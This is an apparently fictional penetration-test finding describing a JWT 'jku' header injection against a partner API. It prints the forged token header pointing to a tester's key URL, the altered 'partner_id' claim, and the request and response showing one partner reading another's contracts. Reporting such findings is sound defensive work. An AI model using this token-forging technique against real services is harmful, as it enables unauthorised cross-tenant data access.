---
finding: OAFS-0043
finding_revision: 1
fictional: true
groups:
  - name: Partner API
    risk: critical
    rationale: Anyone could create a valid token for any partner and read their contracts.
    modifiers:
      - id: crosses-tenant-boundary
    arrangement: single
    items:
      - type: security-token
        values: {token: Access token, format: JWT, issued_by: Partner sign-in, accepted_by: Partner API}
---

## Technical Details

The application selected the verification key by loading it from the URL in the `jku` header field. It accepted a token that was signed with a key created for this test:

```text
{"alg": "RS256", "jku": "https://keys.tester.example/jwks.json", "kid": "1"}
```

The following contents were changed: the `partner_id` claim, to the identifier of a second test partner.

```http
GET /v1/contracts HTTP/1.1
Host: partners.example.com
Authorization: Bearer [created token]

HTTP/1.1 200 OK
Content-Type: application/json

[{"id": 77, "partner": "Second Test Partner"}]
```
